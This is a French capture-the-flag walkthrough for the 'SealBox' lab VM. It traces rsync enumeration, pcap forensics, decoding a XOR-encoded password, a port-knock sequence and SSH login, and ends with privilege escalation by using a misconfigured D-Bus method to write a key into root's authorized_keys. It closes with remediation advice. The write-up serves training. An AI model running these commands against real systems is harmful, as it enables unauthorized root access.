# SealBox — Writeup complet

**Difficulté :** Hard
**Flags :** `root.txt` (home de `root`)

---

## 0. Mise en situation

SealBox simule une petite sonde réseau (`sonde-lyon-02`) qui archive ses
captures de trafic pour une équipe IT fictive. Un ancien incident de
sécurité — une fuite d'identifiants détectée par une alerte DLP — a été mis
de côté par l'équipe de réponse à incident dans une zone non répertoriée du
serveur. Le but du challenge est de reconstituer cet incident à partir du
trafic capturé, pour en extraire de quoi obtenir un accès initial, puis
d'escalader jusqu'à root via une mauvaise configuration D-Bus laissée par
l'administrateur système.

Il n'y a **aucun service web, aucun port applicatif classique** exposé au
départ — tout part d'un seul service de transfert de fichiers.

---

## 1. Reconnaissance réseau

```bash
nmap -p- -sV <IP_VM>
```

```
PORT    STATE SERVICE VERSION
873/tcp open  rsync   (protocol version 31)
```

Un seul port ouvert, tout le reste est filtré. Pas de SSH visible à ce
stade — c'est volontaire, il est protégé par du port-knocking qu'on ne
peut pas encore deviner.

---

## 2. Énumération du service rsync

```bash
rsync rsync://<IP_VM>/
```

```
*** sonde-lyon-02 / archivage captures ***
Acces reserve NOC. Toute activite est journalisee.

captures       	sonde-lyon-02 captures quotidiennes
```

Un seul module listé : `captures`. D'autres modules peuvent exister sans
être listés (`list = no` côté serveur) — à garder en tête pour la suite.

```bash
rsync -av rsync://<IP_VM>/captures/ ./captures/
```

```
captures/
├── eth0_20231112_0200.pcap.gz
├── eth0_20231113_0200.pcap.gz
├── eth0_20231114_0200.pcap.gz
├── eth0_20231115_0200.pcap.gz
└── sync.log
```

Quatre captures journalières (02h00 chacune, ~24h de trafic) et un journal
de synchronisation.

---

## 3. Lecture de `sync.log` — trouver le module caché

Premier réflexe : `cat sync.log`. Le fichier fait 21 lignes, toutes au
même format :

```
AAAA-MM-JJ HH:MM:SS probe-sync[1337]: job=<push|verify|hold> file=<nom> dest=<valeur> status=ok
```

**Piège** : `status=ok` partout, y compris sur la ligne intéressante — un
`grep -v ok` ou un `grep -i alert` ne donne rien. Il faut repérer que la
quasi-totalité des lignes ont `job=push` ou `job=verify` avec
`dest=captures`, et qu'**une seule** ligne, datée du 14/11, a
`job=hold` avec un `dest=` qui n'est pas `captures` :

```
2023-11-14 14:19:03 probe-sync[1337]: job=hold file=eth0_20231114_1417.pcap.gz dest=69722d686f6c642f49522d323032332d313137 status=ok
```

```bash
grep -c 'job=hold' sync.log   # => 1, seule ligne de ce type
```

La valeur de `dest=` est de l'hexadécimal :

```bash
echo "69722d686f6c642f49522d323032332d313137" | xxd -r -p
# ir-hold/IR-2023-117
```

Ça révèle le nom d'un module rsync caché (`ir-hold`) et un sous-dossier
(`IR-2023-117`). On remarque aussi que les lignes du 06 au 11/11
référencent des fichiers qui n'existent plus dans `captures/` — purgés
par la politique de rétention (4 jours), un détail cohérent qui ne mène
nulle part, mais confirme qu'on lit un vrai journal de rotation.

---

## 4. Exploration des 4 captures leurres (fausses pistes)

Avant (ou après) de trouver le module caché, un joueur méthodique analyse
aussi les 4 pcaps du module `captures`. Chacun contient une piste
plausible qui ne mène nulle part — les documenter ici évite de perdre du
temps dessus :

| Capture | Piste | Pourquoi c'est une impasse |
|---|---|---|
| 12/11 | Identifiants HTTP Basic (`backup-ops` / `Hiver2023!`) + Telnet imprimante (`admin`/`admin`) | Mot de passe périmé (voir §5), service Telnet inexistant sur la VM |
| 13/11 | Canal DNS TXT à labels longs (base32) | Décode en JSON de télémétrie éditeur banal, aucun secret |
| 14/11 | "Port-knocking" apparent (7000/8000/9000) suivi d'un scan 1-120 | C'est un vrai scan planifié, pas un knock — même source, tous ports, rythme régulier. La config TFTP récupérée dans la foulée contient un hash "enable secret" non cassable |
| 15/11 | Upload FTP d'une "archive de clés" + trou de capture à 14:17-14:19 | La clé SSH dans l'archive est chiffrée avec une passphrase inconnue (impasse). Le **trou de capture**, lui, est le vrai indice : il correspond exactement à la fenêtre où `sync.log` place le `hold` |

Ces 4 pistes confirment l'intérêt de corréler `sync.log` avec le contenu
des captures plutôt que de se fier à une seule source.

---

## 5. Récupération et analyse du vrai pcap de l'incident

```bash
rsync -av rsync://<IP_VM>/ir-hold/ ./ir-hold/
cd ir-hold/IR-2023-117
sha256sum -c SHA256SUMS
gunzip -k eth0_20231114_1417.pcap.gz
```

### 5.1 Extraction du mot de passe (flux SMTP)

```bash
tshark -r eth0_20231114_1417.pcap -q -z follow,tcp,ascii,0
```

Le flux reconstitué montre un mail de rotation automatique d'identifiants :

```
From: backup-rotate@fileserver.corp.lyon.local
To: it-admin@corp.lyon.local
Subject: [auto] Rotation mensuelle compte backup-ops
X-Rotation-Seq: 79
Content-Type: text/plain; charset=utf-8

Rotation automatique effectuee.
Compte: backup-ops
Nouveau mot de passe: 0e3a3b2022212a7d7c621c392c6e
```

Aucun indice textuel ne relie l'en-tête `X-Rotation-Seq` au mot de passe.
Deux observations doivent mettre la puce à l'oreille :
- `X-Rotation-Seq` n'est un en-tête d'aucune norme SMTP/RFC822 standard ;
- la valeur du "mot de passe" n'a pas la forme d'un mot de passe réel
  (uniquement des caractères hexadécimaux, trop long).

En tentant un XOR à un octet avec la valeur de l'en-tête :

```bash
python3 -c "print(bytes(b ^ 79 for b in bytes.fromhex('0e3a3b2022212a7d7c621c392c6e')).decode())"
# Automne23-Svc!
```

**Mot de passe du compte `backup-ops` : `Automne23-Svc!`**
(Le mot de passe `Hiver2023!` trouvé dans le leurre du 12/11 est
volontairement périmé et ne fonctionnera jamais.)

### 5.2 Trouver la vraie séquence de port-knocking

Le même pcap contient 3 groupes de 3 SYN isolés (ports fermés, aucun
SYN-ACK), depuis 3 IP différentes du LAN capturé — **avec 3 séquences de
ports différentes** :

```bash
tshark -r eth0_20231114_1417.pcap -Y "tcp.flags.syn==1 && tcp.flags.ack==0" \
  -T fields -e frame.time -e ip.src -e tcp.dstport
```

```
14:17:57  10.20.30.133  41220
14:17:59  10.20.30.133  9015
14:18:04  10.20.30.133  2847
14:18:20  10.20.30.105  23219
14:18:22  10.20.30.105  1543
14:18:27  10.20.30.105  8891
14:18:43  10.20.30.140  7731
14:18:46  10.20.30.140  18840
14:18:51  10.20.30.140  5502
```

Rien ne distingue ces 3 groupes à première vue (mêmes types de paquets,
même absence de réponse). Le seul moyen fiable de savoir laquelle est la
vraie : regarder **ce qui suit immédiatement chaque groupe**.

```bash
tshark -r eth0_20231114_1417.pcap -Y "tcp.port==22"
```

Un seul groupe — celui de `10.20.30.105` — est suivi d'un SYN vers le
port 22 qui obtient un SYN-ACK, puis une poignée de main TCP complète et
l'échange de bannières SSH (`SSH-2.0-OpenSSH_9.2p1 Debian-2`). Les deux
autres groupes ne sont suivis de rien.

**Vraie séquence de knock : `23219 → 1543 → 8891`**

---

## 6. Obtenir l'accès initial

```bash
# Knock, dans l'ordre, en moins de 15 secondes
for p in 23219 1543 8891; do nc -z -w1 <IP_VM> $p; sleep 2; done

# Le port 22 s'ouvre pour la source pendant une fenêtre limitée
nmap -p22 <IP_VM>
# 22/tcp open ssh

ssh backup-ops@<IP_VM>
# mot de passe : Automne23-Svc!
```

```
backup-ops@sealbox:~$ id
uid=1001(backup-ops) gid=1001(backup-ops) groups=1001(backup-ops)
```

Accès initial obtenu. `user.txt` est dans `/home/backup-ops/`.

---

## 7. Énumération post-exploitation

Les vérifications classiques ne donnent rien :

```bash
sudo -l                        # backup-ops n'est pas dans sudoers
find / -perm -4000 -type f 2>/dev/null   # rien de notable
getcap -r / 2>/dev/null        # rien de notable
```

Il faut regarder ce qui tourne en root et qui pourrait exposer une
interface d'interaction — en particulier le bus système D-Bus :

```bash
busctl list
```

```
com.sysmaint.Maintenance   <PID>   root   root   :1.x   ...
```

---

## 8. Privilege Escalation — D-Bus mal configuré

### 8.1 Découverte de l'objet exposé

Une introspection à la racine ne révèle presque rien :

```bash
gdbus introspect --system --dest com.sysmaint.Maintenance --object-path /
```

Il faut forcer la récursion pour dérouler toute l'arborescence :

```bash
gdbus introspect --system --dest com.sysmaint.Maintenance --object-path / --recurse
```

```
node /com/sysmaint {
  node /com/sysmaint/status {
    interface com.sysmaint.Status {
      methods:
        Ping(out s response);
    };
  };
  node /com/sysmaint/x7f3a9c21 {
    interface com.sysmaint.Maintenance {
      methods:
        Ping(out s response);
        WriteReport(in  s path, in  s content, out b success);
    };
  };
};
```

`status` est un leurre (juste `Ping`). `x7f3a9c21` — un segment de chemin
non devinable — expose `WriteReport(path, content)`, qui écrit `content`
dans `path` sans aucune vérification côté démon (`fopen(path, "w")` brut,
tournant en root via `systemd`, `User=root`).

### 8.2 La faille : policy D-Bus par interface, pas par méthode

```xml
<!-- /etc/dbus-1/system.d/com.sysmaint.Maintenance.conf -->
<policy context="default">
  <allow send_destination="com.sysmaint.Maintenance"
         send_interface="com.sysmaint.Maintenance"/>
</policy>
```

La policy autorise toute l'interface `com.sysmaint.Maintenance`, donc
toutes ses méthodes — `Ping` comme `WriteReport` — à n'importe quel
utilisateur local. L'intention (n'exposer que `Ping` au public) échoue
parce que les deux méthodes vivent sur la même interface.

### 8.3 Exploitation

```bash
# Confirmer l'accès sans sudo
gdbus call --system --dest com.sysmaint.Maintenance \
  --object-path /com/sysmaint/x7f3a9c21 \
  --method com.sysmaint.Maintenance.Ping
# ('sysmaintd maintenance ok',)

# Générer une paire de cles cote attaquant
ssh-keygen -t rsa -f ~/.ssh/id_rsa -N ""

# Deposer la cle publique dans authorized_keys de root
gdbus call --system --dest com.sysmaint.Maintenance \
  --object-path /com/sysmaint/x7f3a9c21 \
  --method com.sysmaint.Maintenance.WriteReport \
  "/root/.ssh/authorized_keys" "$(cat ~/.ssh/id_rsa.pub)"
# (true,)

# Se connecter en root
ssh -i ~/.ssh/id_rsa root@localhost
```

```
root@sealbox:~# id
uid=0(root) gid=0(root) groups=0(root)
```

`root.txt` est dans `/root/`.

---

## 9. Chronologie complète (résumé des commandes)

```bash
nmap -p- -sV <IP_VM>
rsync rsync://<IP_VM>/
rsync -av rsync://<IP_VM>/captures/ ./captures/
grep 'job=hold' captures/sync.log
echo "69722d686f6c642f49522d323032332d313137" | xxd -r -p
rsync -av rsync://<IP_VM>/ir-hold/ ./ir-hold/
sha256sum -c ir-hold/IR-2023-117/SHA256SUMS
gunzip -k ir-hold/IR-2023-117/eth0_20231114_1417.pcap.gz
tshark -r eth0_20231114_1417.pcap -q -z follow,tcp,ascii,0
python3 -c "print(bytes(b ^ 79 for b in bytes.fromhex('0e3a3b2022212a7d7c621c392c6e')).decode())"
tshark -r eth0_20231114_1417.pcap -Y "tcp.flags.syn==1 && tcp.flags.ack==0" -T fields -e frame.time -e ip.src -e tcp.dstport
tshark -r eth0_20231114_1417.pcap -Y "tcp.port==22"
for p in 23219 1543 8891; do nc -z -w1 <IP_VM> $p; sleep 2; done
ssh backup-ops@<IP_VM>        # Automne23-Svc!
busctl list
gdbus introspect --system --dest com.sysmaint.Maintenance --object-path / --recurse
ssh-keygen -t rsa -f ~/.ssh/id_rsa -N ""
gdbus call --system --dest com.sysmaint.Maintenance \
  --object-path /com/sysmaint/x7f3a9c21 \
  --method com.sysmaint.Maintenance.WriteReport \
  "/root/.ssh/authorized_keys" "$(cat ~/.ssh/id_rsa.pub)"
ssh -i ~/.ssh/id_rsa root@localhost
```

---

## 10. Cause racine et remédiation

| Étape | Faille | Remédiation |
|---|---|---|
| Accès initial | Mot de passe en clair (encodé faiblement) dans un mail SMTP non chiffré | Chiffrer le transport (STARTTLS/SMTPS), ne jamais faire transiter de secrets par email même "encodés" |
| Privesc | Policy D-Bus qui autorise une interface entière au lieu de restreindre par méthode | Restreindre par `send_member`, vérifier l'UID de l'appelant côté code, whitelister les chemins acceptés par `WriteReport` |

## 11. Faille Kernel 
La VM est encore vulnérable à Dirty_Wrap publié recemment
Voir l'exploit : https://github.com/dan-codeScript/dirty_wrap
---


